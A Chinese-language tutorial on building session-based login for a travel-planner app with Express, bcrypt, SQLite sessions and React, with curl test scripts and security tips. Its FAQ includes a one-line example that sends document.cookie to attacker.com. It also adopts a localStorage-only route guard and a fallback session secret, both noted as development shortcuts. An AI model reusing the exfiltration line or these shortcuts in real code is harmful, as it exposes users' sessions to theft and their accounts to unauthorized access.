# TripPlanner Phase 3 實現教學指南

## 📚 目錄
1. [專案架構概述](#專案架構概述)
2. [認證系統設計](#認證系統設計)
3. [後端認證實現](#後端認證實現)
4. [前端認證實現](#前端認證實現)
5. [會話管理](#會話管理)
6. [API 測試](#api-測試)
7. [安全最佳實踐](#安全最佳實踐)
8. [常見問題解決](#常見問題解決)

---

## 專案架構概述

### Phase 3 的目標

Phase 3 實現完整的認證系統，包括用戶註冊、登入、登出和會話管理。

```
前端（Phase 1）+ 後端（Phase 2）+ 認證系統（Phase 3）= 可用的應用
         ↓
    認證系統是應用的基礎
```

### 認證流程圖

```
用戶在前端輸入信息
         ↓
authService 調用 API
         ↓
後端驗證並創建 Session
         ↓
返回用戶信息 + 設置 Cookie
         ↓
前端存儲認證狀態
         ↓
後續請求自動帶上 Cookie
         ↓
PrivateRoute 檢查認證狀態
```

---

## 認證系統設計

### 核心概念

#### 1. 密碼安全

使用 **bcrypt** 進行密碼雜湊：

```typescript
// ❌ 不安全：明文存儲
const user = {
  password: 'myPassword123'  // 危險！
};

// ✅ 安全：bcrypt 雜湊
import bcrypt from 'bcrypt';

const hashedPassword = await bcrypt.hash(password, 10);
// 產出類似：$2b$10$N9qo8uLOickgx2ZMRZoMyeIjZAgcg7b3XeKeJKpE9z8...

// 登入時驗證
const isValid = await bcrypt.compare(inputPassword, hashedPassword);
```

**為什麼使用 bcrypt？**
- ✅ 自動鹽化（防止彩虹表攻擊）
- ✅ 可調整計算成本（future-proof）
- ✅ 業界標準

#### 2. 會話管理

使用 **express-session** + **SQLite Store** 實現會話持久化：

```typescript
// 會話流程
POST /auth/login
  ↓
驗證密碼成功
  ↓
req.session.userId = user.id  // 創建會話
  ↓
Express 自動生成 Session ID
  ↓
存儲到 SQLite 數據庫（sessions.db）
  ↓
返回 Set-Cookie 頭（sessionId）
  ↓
客户端自動存儲 Cookie
  ↓
後續請求自動帶上 Cookie
  ↓
服務器根據 Cookie 恢復會話
```

#### 3. CORS 和 Credentials

跨域請求中傳遞 Cookie 需要特殊配置：

```typescript
// 後端：允許 credentials
app.use(cors({
  origin: 'http://localhost:5173',
  credentials: true  // ← 重要：允許 cookie
}));

app.use(session({
  cookie: {
    httpOnly: true,      // ← 防止 JavaScript 訪問
    secure: false,       // ← 開發環境：false；生產環境：true (HTTPS)
    maxAge: 24 * 60 * 60 * 1000
  }
}));

// 前端：發送 credentials
fetch('http://localhost:3000/auth/login', {
  method: 'POST',
  credentials: 'include',  // ← 重要：包含 cookie
  body: JSON.stringify({ email, password })
});
```

---

## 後端認證實現

### 目錄結構

```
backend/
├── src/
│   ├── controllers/
│   │   └── authController.ts          # 認證邏輯
│   ├── routes/
│   │   └── authRoutes.ts              # 路由定義
│   ├── middleware/
│   │   └── auth.ts                    # 認證中間件
│   ├── types/
│   │   └── connect-sqlite3.d.ts       # 類型定義
│   └── index.ts                       # 應用入口
└── prisma/
    └── schema.prisma                  # 數據模型
```

### 步驟 1：認證控制器

`src/controllers/authController.ts` 包含所有認證邏輯：

```typescript
// 註冊流程
export const register = async (req, res) => {
  1. 驗證輸入（email、username、password）
     └─ email 格式驗證
     └─ 密碼長度檢查（≥6 字符）
  
  2. 檢查唯一性
     └─ Email 是否已存在
     └─ Username 是否已存在
  
  3. 密碼雜湊
     └─ await bcrypt.hash(password, 10)
  
  4. 創建用戶
     └─ prisma.user.create()
  
  5. 建立會話
     └─ req.session.userId = user.id
  
  6. 返回成功響應
};

// 登入流程
export const login = async (req, res) => {
  1. 驗證輸入（password 必需，email 或 username 其一）
  
  2. 查找用戶
     └─ by email 或 by username
  
  3. 驗證密碼
     └─ await bcrypt.compare(password, user.password)
  
  4. 建立會話
     └─ req.session.userId = user.id
  
  5. 返回用戶信息
};

// 獲取當前用戶
export const getCurrentUser = async (req, res) => {
  1. 檢查會話中的 userId
  
  2. 查詢用戶信息
     └─ prisma.user.findUnique()
  
  3. 返回用戶數據（不包含密碼）
};

// 登出
export const logout = (req, res) => {
  1. 銷毀會話
     └─ req.session.destroy()
  
  2. 清除 Cookie
     └─ res.clearCookie('connect.sid')
  
  3. 返回成功信息
};
```

### 步驟 2：認證路由

`src/routes/authRoutes.ts` 定義 API 端點：

```typescript
import { Router } from 'express';
import { register, login, getCurrentUser, logout } from '../controllers/authController';

const router = Router();

// POST /auth/register
router.post('/register', register);

// POST /auth/login
router.post('/login', login);

// GET /auth/me
router.get('/me', (req, res, next) => {
  // 直接檢查會話，無需額外中間件
  if (!req.session.userId) {
    return res.status(401).json({ error: 'Unauthorized' });
  }
  getCurrentUser(req as AuthRequest, res);
});

// POST /auth/logout
router.post('/logout', (req, res) => {
  logout(req as AuthRequest, res);
});

export default router;
```

### 步驟 3：認證中間件

`src/middleware/auth.ts` 用於保護路由：

```typescript
// 驗證會話
export const verifyAuth = (req: AuthRequest, res: Response, next: NextFunction) => {
  if (!req.session.userId) {
    return res.status(401).json({ error: 'Unauthorized' });
  }
  req.userId = req.session.userId;  // 提取 userId 到 request
  next();
};

// 使用方式
app.get('/api/protected', verifyAuth, (req, res) => {
  // 只有認證用戶才能訪問
  const userId = (req as AuthRequest).userId;
  res.json({ message: `Hello user ${userId}` });
});
```

### 步驟 4：集成到 Express

`src/index.ts` 配置中間件和路由：

```typescript
import session from 'express-session';
import SQLiteStore from 'connect-sqlite3';
import authRoutes from './routes/authRoutes';

// ==================
// Session 配置
// ==================
const SQLiteSessionStore = (SQLiteStore as any)(session);

app.use(session({
  store: new SQLiteSessionStore({
    db: 'sessions.db',
    dir: './prisma'  // 存儲到 prisma 目錄
  }),
  secret: process.env.SESSION_SECRET || 'dev-secret-key',
  resave: false,
  saveUninitialized: false,
  cookie: {
    httpOnly: true,                              // JavaScript 無法訪問
    secure: process.env.NODE_ENV === 'production', // 生產環境使用 HTTPS
    maxAge: 24 * 60 * 60 * 1000                  // 24 小時
  }
}));

// ==================
// 路由
// ==================
app.use('/auth', authRoutes);
```

**配置解釋：**

- `store: new SQLiteSessionStore()` - 會話持久化到 SQLite（伺服器重啟後保留）
- `secret` - 加密 Session ID，保護數據安全
- `resave: false` - 未修改的會話不重新保存
- `saveUninitialized: false` - 未初始化的會話不保存
- `httpOnly: true` - 防止 XSS 攻擊（JavaScript 無法訪問 cookie）
- `secure: true` - 僅通過 HTTPS 傳輸（生產環境）

---

## 前端認證實現

### 步驟 1：認證服務

`src/services/authService.ts` 是前端與後端通信的接口：

```typescript
const API_URL = 'http://172.21.195.171:3001';

const authService = {
  // 註冊
  async register(email: string, username: string, password: string) {
    const response = await fetch(`${API_URL}/auth/register`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      credentials: 'include',  // ← 重要：發送 cookie
      body: JSON.stringify({ email, username, password }),
    });
    
    if (!response.ok) {
      const error = await response.json();
      throw new Error(error.error);
    }
    
    const data = await response.json();
    localStorage.setItem('isAuthenticated', 'true');  // ← 新增
    return data;
  },

  // 登入（支援 email 或 username）
  async login(emailOrUsername: string, password: string) {
    const isEmail = emailOrUsername.includes('@');
    const body = isEmail
      ? { email: emailOrUsername, password }
      : { username: emailOrUsername, password };
    
    const response = await fetch(`${API_URL}/auth/login`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      credentials: 'include',
      body: JSON.stringify(body),
    });
    
    if (!response.ok) {
      throw new Error((await response.json()).error);
    }
    
    const data = await response.json();
    localStorage.setItem('isAuthenticated', 'true');  // ← 新增
    return data;
  },

  // 獲取當前用戶
  async getCurrentUser() {
    const response = await fetch(`${API_URL}/auth/me`, {
      credentials: 'include',
    });
    
    if (!response.ok) {
      throw new Error('Not authenticated');
    }
    
    return response.json();
  },

  // 登出
  async logout() {
    try {
      const response = await fetch(`${API_URL}/auth/logout`, {
        method: 'POST',
        credentials: 'include',
      });

      if (!response.ok) {
        throw new Error('Logout failed');
      }
    } finally {
      localStorage.removeItem('isAuthenticated');  // ← 新增
    }
  },

  // 檢查認證狀態
  async isAuthenticated(): Promise<boolean> {
    try {
      await this.getCurrentUser();
      return true;
    } catch {
      return false;
    }
  }
};
```

**新增功能說明：**
- `localStorage.setItem('isAuthenticated', 'true')` - 註冊和登入後設置標誌
- `localStorage.removeItem('isAuthenticated')` - 登出時清除標誌
- 這允許前端在刷新頁面時快速檢查認證狀態

### 步驟 2：登入頁面

`src/pages/LoginPage.tsx` 連接認證服務：

```typescript
import { useState } from 'react';
import { useNavigate } from 'react-router-dom';
import authService from '../services/authService';

export default function LoginPage() {
  const navigate = useNavigate();
  const [emailOrUsername, setEmailOrUsername] = useState('');
  const [password, setPassword] = useState('');
  const [error, setError] = useState('');
  const [isLoading, setIsLoading] = useState(false);

  const handleLogin = async (e: React.FormEvent) => {
    e.preventDefault();
    setError('');
    setIsLoading(true);

    try {
      // 調用認證服務
      await authService.login(emailOrUsername, password);
      
      // 成功後導向 Dashboard
      navigate('/dashboard');
    } catch (err) {
      // 顯示錯誤信息
      setError(err instanceof Error ? err.message : 'Login failed');
    } finally {
      setIsLoading(false);
    }
  };

  return (
    <div className="min-h-screen bg-white flex items-center justify-center">
      <div className="w-full max-w-md">
        <h1 className="text-3xl font-semibold text-center mb-8">Login</h1>
        
        {/* 錯誤提示 */}
        {error && (
          <div className="mb-4 p-3 bg-red-100 text-red-700 rounded">
            {error}
          </div>
        )}
        
        <form onSubmit={handleLogin} className="space-y-4">
          {/* Email/Username */}
          <div>
            <label className="form-label">Email or Username</label>
            <input
              type="text"
              className="form-input"
              placeholder="user@example.com"
              value={emailOrUsername}
              onChange={(e) => setEmailOrUsername(e.target.value)}
              disabled={isLoading}
              required
            />
          </div>
          
          {/* 密碼 */}
          <div>
            <label className="form-label">Password</label>
            <input
              type="password"
              className="form-input"
              placeholder="••••••••"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              disabled={isLoading}
              required
            />
          </div>
          
          {/* 提交按鈕 */}
          <button
            type="submit"
            className="btn-primary w-full disabled:opacity-50"
            disabled={isLoading}
          >
            {isLoading ? 'Logging in...' : 'Login'}
          </button>
        </form>
        
        {/* 註冊鏈接 */}
        <p className="text-center text-sm text-gray-600 mt-6">
          Don't have an account?{' '}
          <Link to="/register" className="text-black font-semibold">
            Register here
          </Link>
        </p>
      </div>
    </div>
  );
}
```

### 步驟 3：受保護路由

`src/components/ProtectedRoute.jsx` 檢查認證狀態：

```typescript
import { Navigate } from 'react-router-dom'

// 簡化版本：直接檢查 localStorage
const isAuthenticated = () => {
  return !!localStorage.getItem('isAuthenticated')
}

export default function ProtectedRoute({ children }) {
  if (!isAuthenticated()) {
    return <Navigate to="/login" replace />
  }

  return children
}
```

**設計決策說明：**

我們選擇了簡化版本而不是複雜的 useEffect 方案，原因是：
- ✅ 開發環境足夠簡潔
- ✅ localStorage 在 Phase 3 足夠可靠
- ✅ 減少不必要的 API 調用
- ⚠️ 生產環境應改用 useEffect + getCurrentUser() 進行完整驗證

**在 App.jsx 中使用：**

```typescript
import ProtectedRoute from './components/ProtectedRoute'

export default function App() {
  return (
    <Routes>
      <Route path="/login" element={<LoginPage />} />
      <Route path="/register" element={<RegisterPage />} />
      
      {/* 受保護的路由 */}
      <Route element={<ProtectedRoute><MainLayout /></ProtectedRoute>}>
        <Route path="/dashboard" element={<DashboardPage />} />
        <Route path="/itineraries" element={<ItinerariesPage />} />
        {/* 其他受保護的路由... */}
      </Route>
    </Routes>
  )
}
```

---

## 會話管理

### 會話生命周期

```
1. 用戶登入
   └─ POST /auth/login
   └─ 服務器創建 Session 記錄
   └─ 返回 Cookie (connect.sid)

2. 瀏覽器自動存儲 Cookie
   └─ 後續每個請求都帶上 Cookie

3. 服務器識別會話
   └─ 從 Cookie 獲取 Session ID
   └─ 從數據庫查找會話信息
   └─ 恢復 req.session 對象

4. 請求完成
   └─ 如果會話修改，自動保存到數據庫

5. 用戶登出
   └─ POST /auth/logout
   └─ 服務器銷毀 Session 記錄
   └─ 清除 Cookie
```

### SQLite 會話存儲

會話數據存儲在 `prisma/sessions.db`：

```bash
# 檢查會話數據庫
sqlite3 backend/prisma/sessions.db

# 查看會話表
sqlite> .tables
# 輸出: sessions

# 查看會話內容
sqlite> SELECT * FROM sessions;
# 輸出: sid | sess | expire
```

### 會話持久化的優勢

```
❌ 內存存儲（默認）
   └─ 伺服器重啟後丟失
   └─ 多伺服器難以共享

✅ SQLite 存儲
   └─ 伺服器重啟後保留
   └─ 簡單可靠
   └─ 適合小規模應用

✅ Redis/Memcached
   └─ 高性能
   └─ 易於橫向擴展
   └─ 適合大規模應用
```

---

## API 測試

### 使用 curl 測試

#### 1. 註冊

```bash
curl -X POST http://172.21.195.171:3001/auth/register \
  -H "Content-Type: application/json" \
  -d '{
    "email": "user@example.com",
    "username": "testuser",
    "password": "password123"
  }'

# 預期響應
{
  "message": "User registered successfully",
  "user": {
    "id": 1,
    "email": "user@example.com",
    "username": "testuser"
  }
}
```

#### 2. 登入（並保存 Cookie）

```bash
curl -X POST http://172.21.195.171:3001/auth/login \
  -H "Content-Type: application/json" \
  -c cookies.txt \
  -d '{
    "email": "user@example.com",
    "password": "password123"
  }'

# -c cookies.txt 將 cookie 保存到文件
```

#### 3. 驗證會話

```bash
curl http://172.21.195.171:3001/auth/me \
  -b cookies.txt

# -b cookies.txt 使用之前保存的 cookie
# 預期響應
{
  "user": {
    "id": 1,
    "email": "user@example.com",
    "username": "testuser"
  }
}
```

#### 4. 登出

```bash
curl -X POST http://172.21.195.171:3001/auth/logout \
  -b cookies.txt

# 預期響應
{
  "message": "Logout successful"
}
```

#### 5. 驗證登出後無法訪問

```bash
curl http://172.21.195.171:3001/auth/me \
  -b cookies.txt

# 預期響應（401 錯誤）
{
  "error": "Unauthorized"
}
```

### 完整測試腳本

```bash
#!/bin/bash

API_URL="http://172.21.195.171:3001"
COOKIES="cookies.txt"

# 清除舊 cookies
rm -f $COOKIES

echo "1. 測試註冊..."
curl -X POST $API_URL/auth/register \
  -H "Content-Type: application/json" \
  -d '{
    "email": "test@example.com",
    "username": "testuser",
    "password": "testpass123"
  }' | jq .

echo -e "\n2. 測試登入..."
curl -X POST $API_URL/auth/login \
  -H "Content-Type: application/json" \
  -c $COOKIES \
  -d '{
    "email": "test@example.com",
    "password": "testpass123"
  }' | jq .

echo -e "\n3. 測試獲取當前用戶..."
curl $API_URL/auth/me -b $COOKIES | jq .

echo -e "\n4. 測試登出..."
curl -X POST $API_URL/auth/logout -b $COOKIES | jq .

echo -e "\n5. 測試登出後訪問..."
curl $API_URL/auth/me -b $COOKIES | jq .
```

---

## 安全最佳實踐

### 1. 密碼安全

```typescript
// ✅ 使用 bcrypt
const hashedPassword = await bcrypt.hash(password, 10);

// ❌ 避免
const hashedPassword = crypto.createHash('sha256').update(password).digest();
// sha256 太快，容易被暴力破解

// ❌ 絕對不要
const hashedPassword = password;  // 明文存儲！
```

**為什麼 bcrypt 優於 SHA256？**
- bcrypt 故意設計得慢（每次需要 ~100ms）
- 防止暴力破解
- 可調整成本參數（future-proof）

### 2. Session 安全

```typescript
// ✅ 推薦配置
{
  httpOnly: true,      // 防止 XSS（JavaScript 無法訪問）
  secure: true,        // 生產環境強制 HTTPS
  sameSite: 'strict',  // 防止 CSRF
  maxAge: 24 * 60 * 60 * 1000  // 24 小時過期
}

// ❌ 不安全配置
{
  httpOnly: false,     // Cookie 暴露給 JavaScript
  secure: false,       // HTTP 明文傳輸
  maxAge: 365 * 24 * 60 * 60 * 1000  // 1 年過期，太長
}
```

### 3. 輸入驗證

```typescript
// ✅ 驗證 Email 格式
const isValidEmail = (email: string): boolean => {
  const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  return emailRegex.test(email);
};

// ✅ 驗證密碼強度
const isPasswordStrong = (password: string): boolean => {
  return password.length >= 6;
  // 實際應用可添加更多規則：
  // - 至少 8 字符
  // - 包含大小寫字母
  // - 包含數字和特殊字符
};

// ❌ 無驗證
const user = await prisma.user.create({
  data: {
    email: req.body.email,  // 直接使用用戶輸入！
    password: req.body.password
  }
});
```

### 4. 錯誤信息

```typescript
// ✅ 通用錯誤信息（安全）
if (!user || !isPasswordValid) {
  return res.status(401).json({ error: 'Invalid email/username or password' });
}

// ❌ 具體錯誤信息（不安全）
if (!user) {
  return res.status(404).json({ error: 'Email not found' });
}
// 這洩露了哪些 email 在系統中

if (!isPasswordValid) {
  return res.status(401).json({ error: 'Wrong password' });
}
// 這確認了用戶存在
```

### 5. Rate Limiting（待實現）

```typescript
// 應添加速率限制防止暴力破解
import rateLimit from 'express-rate-limit';

const loginLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,  // 15 分鐘
  max: 5,                     // 最多 5 次失敗嘗試
  message: 'Too many login attempts, please try again later'
});

router.post('/login', loginLimiter, login);
```

---

## 常見問題解決

### Q1: 為什麼使用 httpOnly cookie？

**A:** 
```javascript
// ❌ 無 httpOnly：Cookie 暴露給 JavaScript
// 任何第三方腳本都可以竊取 token
fetch('http://attacker.com/steal?token=' + document.cookie)

// ✅ httpOnly：JavaScript 無法訪問
// document.cookie 是空的
// Cookie 由瀏覽器自動管理和發送
```

### Q2: 為什麼需要 credentials: 'include'？

**A:**
```typescript
// ❌ 沒有 credentials: 'include'
fetch('http://localhost:3000/auth/login', {
  method: 'POST',
  body: JSON.stringify(...)
  // Cookie 不會被發送或接收！
});

// ✅ 使用 credentials: 'include'
fetch('http://localhost:3000/auth/login', {
  method: 'POST',
  credentials: 'include',  // ← 重要
  body: JSON.stringify(...)
  // Cookie 正常工作
});
```

### Q3: Session vs Token 有什麼區別？

**A:**

| 特性 | Session | Token (JWT) |
|------|---------|-----------|
| **存儲** | 服務器 | 客户端 |
| **大小** | 小（只存 ID） | 大（包含數據） |
| **撤銷** | 立即生效 | 需要等待過期 |
| **擴展性** | 難以擴展 | 易於擴展 |
| **安全** | CSRF 風險 | 需要 HTTPS |
| **適用** | 傳統 Web | API/SPA |

**Phase 3 選擇 Session 的原因：**
- ✅ 傳統 Web 應用標準
- ✅ 安全性好（httpOnly）
- ✅ CSRF 保護內置
- ✅ 實現簡單

### Q4: 如何在多伺服器環境中共享會話？

**A:**
```typescript
// 目前使用 SQLite（單伺服器）
app.use(session({
  store: new SQLiteSessionStore()
}));

// 擴展到多伺服器時，使用 Redis
import RedisStore from 'connect-redis';
import { createClient } from 'redis';

const redisClient = createClient();

app.use(session({
  store: new RedisStore({ client: redisClient })
}));

// 所有伺服器共享同一個 Redis 實例
```

### Q5: 如何實現「記住我」功能？

**A:**
```typescript
// 登入時接受 rememberMe 參數
app.post('/auth/login', async (req, res) => {
  const { email, password, rememberMe } = req.body;
  
  // ... 驗證密碼 ...
  
  // 根據 rememberMe 設置不同的 maxAge
  const maxAge = rememberMe
    ? 30 * 24 * 60 * 60 * 1000  // 30 天
    : 24 * 60 * 60 * 1000;      // 24 小時
  
  req.session.cookie.maxAge = maxAge;
  req.session.userId = user.id;
  
  res.json({ message: 'Login successful' });
});
```

### Q6: 前端如何知道是否已登入？

**A:**
```typescript
// 方法 1：調用 /auth/me
async function isAuthenticated() {
  try {
    await fetch('/auth/me', { credentials: 'include' });
    return true;
  } catch {
    return false;
  }
}

// 方法 2：使用 localStorage（不夠安全）
// ❌ 避免
localStorage.setItem('isAuthenticated', 'true');

// 方法 3：useAuth Hook（推薦）
function useAuth() {
  const [user, setUser] = useState(null);
  const [loading, setLoading] = useState(true);
  
  useEffect(() => {
    authService.getCurrentUser()
      .then(setUser)
      .catch(() => setUser(null))
      .finally(() => setLoading(false));
  }, []);
  
  return { user, loading, isAuthenticated: !!user };
}
```

### Q7: CORS 為什麼很重要？

**A:**
```typescript
// ❌ 無 CORS：瀏覽器阻止跨域請求
// frontend (localhost:5173) → backend (localhost:3000)
// 被瀏覽器 CORS 政策阻止

// ✅ CORS 配置
app.use(cors({
  origin: 'http://localhost:5173',
  credentials: true
}));
// 現在允許跨域請求和 cookie

// Origin 的值
'*'                          // 允許所有（不安全）
'http://localhost:5173'      // 特定域
['http://a.com', 'http://b.com']  // 多個域
```

### Q8: 為什麼在 WSL 環境使用 IP 地址而不是 localhost？

**A:**

WSL2 的網絡結構特殊，Windows 主機和 WSL 虛擬機使用不同的 localhost：

```
Windows 主機（瀏覽器）
    ↓
  localhost:5173  (Windows localhost)
    ↗
  172.21.195.171:5173  (WSL 虛擬機 IP) ← 正確的做法
    
WSL 虛擬機（後端）
    ↓
  localhost:3001  (WSL localhost)
```

**解決方案：**

1. **找出 WSL IP 地址：**
   ```bash
   ip addr show eth0 | grep "inet " | awk '{print $2}' | cut -d/ -f1
   # 輸出: 172.21.195.171
   ```

2. **更新前端 API URL：**
   ```typescript
   const API_URL = 'http://172.21.195.171:3001';
   ```

3. **確保後端 CORS 配置包含 WSL IP：**
   ```typescript
   // .env
   CORS_ORIGINS=http://localhost:5173,http://172.21.195.171:5173
   ```

**為什麼這不影響生產環境？**
- 生產環境前後端在同一伺服器或使用域名（如 api.example.com）
- WSL 只是開發環境的特殊情況

---

## 總結

Phase 3 建立了完整的認證系統：

✅ **後端認證 API** - 註冊、登入、登出、會話檢查  
✅ **會話管理** - SQLite 持久化，安全 Cookie  
✅ **前端集成** - 認證服務、ProtectedRoute、錯誤處理  
✅ **安全實踐** - bcrypt 密碼雜湊、httpOnly Cookie、輸入驗證  
✅ **可測試性** - 完整的 API 端點，易於 curl 測試  
✅ **localStorage 狀態管理** - 快速認證檢查  
✅ **WSL 網絡支持** - 使用虛擬機 IP 地址確保跨域通信  

### 實現過程中遇到的關鍵問題與解決方案

#### 1. 前端無法連接到後端 (net::ERR_CONNECTION_REFUSED)

**問題：** WSL2 環境中，Windows 瀏覽器使用 localhost:3001 無法連接到 WSL 虛擬機內的後端。

**根本原因：** WSL2 是虛擬機，Windows 主機和 WSL 有不同的 localhost 命名空間。

**解決方案：**
1. 獲取 WSL 虛擬機 IP：`ip addr show eth0`
2. 將後端 API URL 改為 IP 地址：`http://172.21.195.171:3001`
3. 更新後端 CORS 配置以允許該 IP

#### 2. 登入成功但無法進入 Dashboard

**問題：** authService.login() 返回成功，但 navigate('/dashboard') 沒有效果，頁面停留在登入頁。

**根本原因：** ProtectedRoute 檢查 localStorage 中的 `isAuthenticated` 標誌，但 authService 沒有設置它。

**解決方案：**
```typescript
// 在 authService.register() 和 login() 中加入
localStorage.setItem('isAuthenticated', 'true');

// 在 authService.logout() 中加入
localStorage.removeItem('isAuthenticated');
```

#### 3. 前端修改代碼後瀏覽器還是用舊代碼

**問題：** 修改了 authService.ts 的 API_URL，但瀏覽器還是連接到舊的端口。

**根本原因：** Vite dev server 的熱重載有時不完全，尤其是服務層的改動。

**解決方案：**
1. 完全停止前端服務（Ctrl+C）
2. 清除 Vite 緩存：`rm -rf frontend/.vite`
3. 重新啟動：`npm run dev`
4. 瀏覽器硬重新整理（Ctrl+Shift+R）

### 測試清單

- [x] 後端編譯無誤
- [x] 前端編譯無誤
- [x] 註冊新用戶成功
- [x] 登入已註冊用戶成功
- [x] 登入後能進入 Dashboard
- [x] ProtectedRoute 正確重導向未認證用戶
- [ ] 獲取當前用戶信息正確（待 Phase 4 完善）
- [ ] 登出後無法訪問受保護路由（待實現登出按鈕）
- [ ] 密碼驗證失敗返回 401
- [ ] Email/Username 重複返回 400

### 下一步（Phase 4）

Phase 4 將實現景點管理 CRUD API：
- 景點新增、修改、刪除
- 景點搜尋（Google Places API）
- 景點分類和篩選
- 真實用戶數據整合（替換 mock 數據）

敬請期待 PHASE4_TUTORIAL.md！
